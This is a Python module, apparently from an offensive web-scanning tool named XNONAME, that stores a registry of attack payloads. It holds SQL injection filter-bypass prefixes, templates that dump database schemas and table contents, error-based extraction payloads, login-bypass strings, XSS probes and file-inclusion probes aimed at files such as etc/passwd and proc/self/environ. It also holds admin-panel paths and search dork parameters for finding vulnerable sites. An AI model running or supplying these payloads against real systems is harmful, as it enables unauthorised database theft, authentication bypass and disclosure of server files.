"""Centralized payload, error signature, and tamper registry for XNONAME."""

from dataclasses import dataclass
from pathlib import Path
import re
from typing import Dict, List, Optional, Tuple


DATA_DIR = Path(__file__).resolve().parent.parent / "data"
MARKER_TEXT = "xnoname"
MARKER_HEX = "0x786e6f6e616d65"  # hex("xnoname")


@dataclass(frozen=True)
class TamperProfile:
    """Defines a SQLi UNION/whitespace bypass profile."""

    name: str
    union_prefix: str
    space_token: str = "+"


class PayloadRegistry:
    """Immutable-style registry of SQLi, XSS, LFI, and Auth payloads."""

    SQL_ERROR_PATTERNS: Tuple[str, ...] = (
        r"Warning:\s*mysql_",
        r"MySQL\s*(Error|ODBC|Driver)",
        r"supplied argument is not a valid MySQL",
        r"on MySQL result index",
        r"MariaDB server version",
        r"error in your SQL syntax",
        r"unexpected end of SQL command",
        r"SQL command not properly ended",
        r"Unclosed quotation mark",
        r"Incorrect syntax near",
        r"PostgreSQL query failed",
        r"pg_connect|pg_exec|psycopg2|PSQLException",
        r"ORA-\d{4,5}",
        r"Oracle\s*(ODBC|Error|Driver)",
        r"Microsoft JET Database Engine",
        r"Microsoft OLE DB Provider for SQL Server",
        r"ADODB\.(Command|Field)",
        r"ODBC\s*(SQL|Driver|Error)",
        r"JDBC\s*(SQL|MySQL|Oracle|Driver|error)",
        r"DB2\s*(ODBC|error|Driver)",
        r"SQLite\.Exception|sqlite3\.OperationalError|SQLITE_ERROR",
        r"System\.Data\.SqlClient",
        r"SQLSTATE\[[0-9A-Z]{5}\]",
        r"PDOException",
        r"org\.hibernate\.exception",
        r"QueryFailedError|SequelizeDatabaseError|PrismaClientKnownRequestError",
        r"XPATH syntax error",
    )

    ORDER_BY_PREFIXES: Tuple[str, ...] = (
        "+order+by+",
        "/**8**/order/**8**/by/**8**/",
        "+/*!50000order*/+/*!50000by*/+",
        "%0aorder%0aby%0a",
        "%09order%09by%09",
    )

    TAMPER_PROFILES: Tuple[TamperProfile, ...] = (
        TamperProfile("standard", "+and+0+union+select+"),
        TamperProfile("union_all", "+and+0+union+all+select+"),
        TamperProfile("comment_inline", "/**8**/and/**8**/0/**8**//*!50000UniOn*//**8**//*!50000select*//**8**/"),
        TamperProfile("mod_bypass", "/**8**/and/**8**/mod(9,9)/**8**//*!50000union*//**8**//*!50000select*//**8**/"),
        TamperProfile("div_urlencode", "+div+0+/*!50000%55NIoN*/+/*!50000%53eLEct*/+"),
        TamperProfile("newline_mix", "%0aand%0a0%0aUniON%0aselect%0A"),
        TamperProfile("tab_bypass", "%09and%090%09/*!50000UniOn*/%09/*!50000SeLeCt*/%09"),
        TamperProfile("vtab_bypass", "%0band%0b0%0bunion%0bselect%0b"),
        TamperProfile("nbsp_bypass", "%a0and%a00%a0/*!50000union*/%a0/*!50000select*/%a0"),
        TamperProfile("sci_notation", "e0and%200e0/*!50000union*//*!50000select*/"),
        TamperProfile("paren_wrap", "+and(0)/*!50000union*//*!50000all*//*!50000select*/"),
        TamperProfile("mysql_00000", "+and+0+/*!00000union*/+/*!00000select*/+"),
        TamperProfile("hex_keyword", "+and+0+/*!%75%6e%69%6f%6e*/+/*!%73%65%6c%65%63%74*/+"),
        TamperProfile("basic_versioned", "/**//*!12345UNION+SELECT*//**/"),
    )

    DIOS_TEMPLATES: Tuple[str, ...] = (
        "(select(@x)from(select(@x:=0x00),(select(0)from(information_schema.columns)where(table_schema=database())and(0x00)in(@x:=concat(@x,0x3c6c693e,table_name,0x3a3a,column_name))))x)",
        "(select(@x)/*!50000from*/(/*!50000select*/(@x:=0x00),(select(0)/*!From*/(/*!50000information_schema.columns*/)/*!50000where*/(table_schema=database/**_**/())and(0x00)in(@x:=/*!50000coNcat*/(@x,0x3c6c693e,/*!50000table_name*/,0x3a3a,/*!50000column_name*/))))x)",
        "(Select+export_set(5,@:=0,(select+count(*)from(information_schema.columns)where@:=export_set(5,export_set(5,@,table_name,0x3c6c693e,2),column_name,0x3a3a,2)),@,2))",
        "(select+group_concat(0x3c6c693e,table_name,0x3a3a,column_name)+from+information_schema.columns+where+table_schema=database())",
    )

    SCHEMA_QUERIES: Tuple[str, ...] = (
        "(select%20group_concat(0x3c6c693e,schema_name,0x3c6c693e)%20from%20information_schema.schemata)",
        "(select%20group_concat(0x3c6c693e,/*!50000schema_name*/,0x3c6c693e)%20/*!50000from*/%20/*!50000information_schema.schemata*/)",
    )

    DUMP_TEMPLATES: Tuple[str, ...] = (
        "(SELECT(@x)FROM(SELECT(@x:=0x00),(SELECT(@x)FROM({table})WHERE(@x)IN(@x:=CONCAT(0x20,@x,0x3c6c693e,{columns}))))x)",
        "(SELECT+GROUP_CONCAT(0x3c6c693e,{columns})+FROM+{table})",
    )

    ERROR_BASED_PAYLOADS: Tuple[str, ...] = (
        "+AND+extractvalue(1,concat(0x7e,({expr}),0x7e))--+",
        "+AND+updatexml(1,concat(0x7e,({expr}),0x7e),1)--+",
        "+AND+/*!50000extractvalue*/(1,/*!50000concat*/(0x7e,({expr}),0x7e))--+",
        "+AND+/*!50000updatexml*/(1,/*!50000concat*/(0x7e,({expr}),0x7e),1)--+",
        "+AND+GTID_SUBSET(CONCAT(0x7e,({expr}),0x7e),1)--+",
        "+AND+JSON_KEYS((SELECT+CONVERT((SELECT+CONCAT(0x7e,({expr}),0x7e))+USING+utf8)))--+",
        "+AND+EXP(~(SELECT*FROM(SELECT+CONCAT(0x7e,({expr}),0x7e))x))--+",
        "+AND+(select+1+from(select+count(*),concat(0x7e,({expr}),0x7e,floor(rand(0)*2))x+from+information_schema.tables+group+by+x)a)--+",
        "'+AND+extractvalue(1,concat(0x7e,({expr}),0x7e))--+",
        "'+AND+updatexml(1,concat(0x7e,({expr}),0x7e),1)--+",
        "+AND+1=CAST(CHAR(126)+CAST(({expr})+AS+varchar(4000))+CHAR(126)+AS+int)--+",
        "+AND+1=CONVERT(int,CHAR(126)+CAST(({expr})+AS+varchar(4000))+CHAR(126))--+",
        "'+AND+1=CONVERT(int,CHAR(126)+CAST(({expr})+AS+varchar(4000))+CHAR(126))--+",
    )

    LOGIN_BYPASS_PAYLOADS: Tuple[str, ...] = (
        "' OR '1'='1",
        "' OR 1=1-- -",
        "' OR 1=1 LIMIT 1-- -+",
        "' OR '1'='1'-- -",
        "' OR '1'='1'/*",
        "' OR 1=1#",
        "'=''or'",
        "admin'--",
        "admin'-- -",
        "admin'#",
        "admin'/*",
        "admin' or '1'='1",
        "admin' or '1'='1'--",
        "admin' or '1'='1'#",
        "admin' or 1=1--",
        "' OR 'x'='x",
        "') OR ('1'='1",
        "') OR ('1'='1'--",
        "')) OR (('1'='1",
        '" OR "1"="1',
        '" OR 1=1-- -',
        '" OR ""="',
        '") OR ("1"="1',
        "'/**/OR/**/1=1--+-",
        "'/**/OR/**/'a'='a",
        "' UNION SELECT 1,1,1-- -",
        "1' OR '1'='1' ORDER BY 1--+",
        "or 1=1--",
        "or true--",
        "' OR TRUE--",
    )

    XSS_PROBES: Tuple[str, ...] = (
        '"><div id="xnoname_xss">xnoname</div>',
        "'\"><script>/*xnoname*/</script>",
        '"><svg/onload=/*xnoname*/1>',
        "'\"><svg onload=/*xnoname*/confirm(1)>",
        '"><img src=x onerror=/*xnoname*/1>',
        "'\"><details open ontoggle=/*xnoname*/1>",
        '"><body onload=/*xnoname*/1>',
        "'><iframe srcdoc='<script>/*xnoname*/</script>'>",
        '" autofocus onfocus=/*xnoname*/1 x="',
        "' autofocus onfocus=/*xnoname*/1 x='",
        '"><input onfocus=/*xnoname*/1 autofocus>',
        '"><video><source onerror=/*xnoname*/1>',
        '"><audio src=x onerror=/*xnoname*/1>',
        '"><marquee onstart=/*xnoname*/1>',
        "javascript:/*xnoname*/1",
        "{{7*7}}xnoname",
        "${7*7}xnoname",
        '"><math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=/*xnoname*/1>">',
    )

    LFI_PROBES: Tuple[str, ...] = (
        "etc/passwd",
        "etc/passwd%00",
        "etc/hosts",
        "etc/issue",
        "proc/self/environ",
        "proc/self/cmdline",
        "proc/version",
        "var/log/apache2/access.log",
        "var/log/nginx/access.log",
        "windows/win.ini",
        "winnt/win.ini",
        "boot.ini",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=string.rot13/resource=index.php",
        "....//....//....//etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    )

    DEFAULT_ADMIN_PATHS: Tuple[str, ...] = (
        "admin/",
        "admin.php",
        "administrator/",
        "login/",
        "login.php",
        "wp-admin/",
        "wp-login.php",
        "panel/",
        "dashboard/",
        "cpanel/",
        "user/login",
        "auth/login",
    )

    DEFAULT_DORK_PARAMS: Tuple[str, ...] = (
        "?id=",
        "?cat=",
        "?page=",
        "?item=",
        "?newsid=",
        "?product_id=",
        "?article=",
        "?view=",
    )

    DEFAULT_COUNTRY_TLDS: Tuple[str, ...] = (
        "site:.com",
        "site:.org",
        "site:.net",
        "site:.edu",
        "site:.gov",
        "site:.id",
        "site:.uk",
    )

    @classmethod
    def _read_data_lines(cls, filename: str) -> List[str]:
        path = DATA_DIR / filename
        if not path.is_file():
            return []
        lines: List[str] = []
        for raw in path.read_text(encoding="utf-8", errors="ignore").splitlines():
            cleaned = raw.strip()
            for ch in ("\ufeff", "\u202a", "\u202b", "\u202c"):
                cleaned = cleaned.replace(ch, "")
            if cleaned:
                lines.append(cleaned)
        return list(dict.fromkeys(lines))

    @classmethod
    def get_admin_paths(cls) -> Tuple[str, ...]:
        """Return admin panel paths from data/admin_panels.txt merged with defaults."""
        loaded = cls._read_data_lines("admin_panels.txt")
        merged = list(dict.fromkeys([*cls.DEFAULT_ADMIN_PATHS, *(p.lstrip("/") for p in loaded)]))
        return tuple(merged)

    @classmethod
    def get_dork_params(cls) -> Tuple[str, ...]:
        """Return dork query parameters from data/dork_params.txt or defaults."""
        loaded = cls._read_data_lines("dork_params.txt")
        return tuple(loaded) if loaded else cls.DEFAULT_DORK_PARAMS

    @classmethod
    def get_country_tlds(cls) -> Tuple[str, ...]:
        """Return valid site: TLDs from data/country_tlds.txt or defaults."""
        loaded = cls._read_data_lines("country_tlds.txt")
        valid = [
            item
            for item in loaded
            if item.startswith("site:") and len(item) > 5 and item not in ("site:No", "site:Nama")
        ]
        return tuple(valid) if valid else cls.DEFAULT_COUNTRY_TLDS

    @classmethod
    def get_tamper_profiles(cls) -> Tuple[TamperProfile, ...]:
        """Return built-in TamperProfiles plus normalized prefixes from data/union_tampers.txt."""
        profiles: List[TamperProfile] = list(cls.TAMPER_PROFILES)
        seen_prefixes = {p.union_prefix for p in profiles}

        for idx, raw in enumerate(cls._read_data_lines("union_tampers.txt"), start=1):
            if "$colom" in raw or "REVERSE(" in raw:
                continue
            prefix = raw
            if not re.match(r"^(?:[+/%\*a-z0-9]*(?:and|div)\b)", prefix, re.IGNORECASE):
                prefix = f"+and+0{prefix}" if prefix.startswith(("+", "/")) else f"+and+0+{prefix}"
            if not prefix.endswith(("+", "*/", "%0A", "%0a", "%09", "%0c", "/**/")):
                prefix = f"{prefix}+"
            if prefix not in seen_prefixes:
                seen_prefixes.add(prefix)
                profiles.append(TamperProfile(name=f"custom_union_{idx}", union_prefix=prefix))

        return tuple(profiles)

    @classmethod
    def detect_sql_error(cls, body: str) -> Optional[str]:
        """Return the matched SQL error pattern if present in response body."""
        for pattern in cls.SQL_ERROR_PATTERNS:
            if re.search(pattern, body, re.IGNORECASE):
                return pattern
        return None
